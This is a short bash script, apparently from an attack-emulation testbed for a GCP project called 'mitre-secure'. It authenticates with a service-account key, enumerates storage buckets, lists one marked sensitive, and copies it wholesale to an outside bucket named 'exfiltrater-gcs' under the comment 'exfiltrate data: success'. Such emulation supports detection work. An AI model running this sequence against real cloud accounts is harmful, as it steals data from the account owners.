#!/usr/bin/env bash
source "$(dirname "$0")/common.sh"

PROJECT_ID="${PROJECT_SECURE:-mitre-secure}"
PROJECT_NUMBER=$(get_project_number "${PROJECT_ID}")
run_gcloud config set project "$PROJECT_ID"

# authenticate
run_gcloud auth activate-service-account --key-file key2.json

# find buckets in project
run_gsutil ls -p "${PROJECT_ID}"

# check contents in bucket
run_gsutil ls gs://"${PROJECT_ID}"-sensitive-ab16/

# exfiltrate data: success
run_gsutil -m cp -R gs://"${PROJECT_ID}"-sensitive-ab16/ gs://exfiltrater-gcs
